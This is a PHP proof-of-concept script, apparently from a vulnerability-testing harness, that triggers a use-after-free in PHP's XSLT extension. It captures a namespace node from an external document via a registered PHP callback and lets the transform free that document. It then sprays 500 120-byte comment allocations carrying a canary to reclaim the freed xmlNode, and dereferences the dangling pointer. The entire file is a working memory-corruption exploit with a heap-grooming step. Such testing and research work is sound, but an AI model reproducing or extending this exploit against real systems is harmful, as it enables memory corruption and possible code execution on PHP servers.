<?php
// 22621 reclaim attempt — XSLT external document UAF
//
// UAF: xsltFreeTransformContext(ctxt) at xsltprocessor.c:413 frees the
// external document's xmlNodes (120 bytes each, system malloc).
// Accessing $stored_ns->parentNode triggers php_dom_object_get_data(obj)
// at php_dom.c:324 where obj is a freed xmlNode.
//
// Spec issue: free_ptr=(void*)ctxt evaluates to xsltTransformContextPtr
// (a large struct), not the xmlNode (120 bytes) that's actually freed
// inside xsltFreeTransformContext. The oracle records ctxt in freed_ptrs
// but checks obj (xmlNode*) at the use site — these never match.
//
// Reclaim strategy: spray 120-byte allocations via libxml2 (system malloc)
// with canary at offset 0 (the _private field of xmlNode).

error_reporting(0);

$stored_ns = null;

function capture_ns($nodes) {
    global $stored_ns;
    if (is_array($nodes)) {
        foreach ($nodes as $node) {
            if ($node instanceof DOMNameSpaceNode) {
                $stored_ns = $node;
            }
        }
    }
    return "captured";
}

$ext_path = __DIR__ . '/22621/external.xml';

$xsl = new DOMDocument();
$xsl->loadXML('<?xml version="1.0"?>
<xsl:stylesheet version="1.0"
    xmlns:xsl="http://www.w3.org/1999/XSL/Transform"
    xmlns:php="http://php.net/xsl">
  <xsl:template match="/">
    <result>
      <xsl:value-of select="php:function(
          \'capture_ns\',
          document(\'' . $ext_path . '\')/*/namespace::*
      )"/>
    </result>
  </xsl:template>
</xsl:stylesheet>');

$doc = new DOMDocument();
$doc->loadXML('<input/>');

$proc = new XSLTProcessor();
$proc->registerPHPFunctions();
$proc->importStylesheet($xsl);

// Transform — xsltFreeTransformContext frees external doc xmlNodes (120 bytes)
$result = $proc->transformToXml($doc);

// Spray: reclaim freed 120-byte xmlNode (system malloc) with canary at offset 0
$canary_hex = getenv('RECLAIM_CANARY');
$canary = $canary_hex ? hex2bin($canary_hex) : str_repeat("\x41", 8);

// 120-byte allocation via xmlStrdup: 119 chars + null = 120 bytes
// canary goes at offset 0 (overlays xmlNode._private)
$spray_content = str_pad($canary, 119, "\x00");

$spray_doc = new DOMDocument();
$spray = [];
for ($i = 0; $i < 500; $i++) {
    // createComment allocates: xmlNode (120 bytes) + content via xmlStrdup (120 bytes)
    // The content has canary at offset 0
    $spray[] = $spray_doc->createComment($spray_content);
}

// Trigger use: access parentNode on namespace node from freed external doc
// php_dom_object_get_data(obj) reads obj->_private where obj is freed xmlNode
@$stored_ns->parentNode;

exit(0);
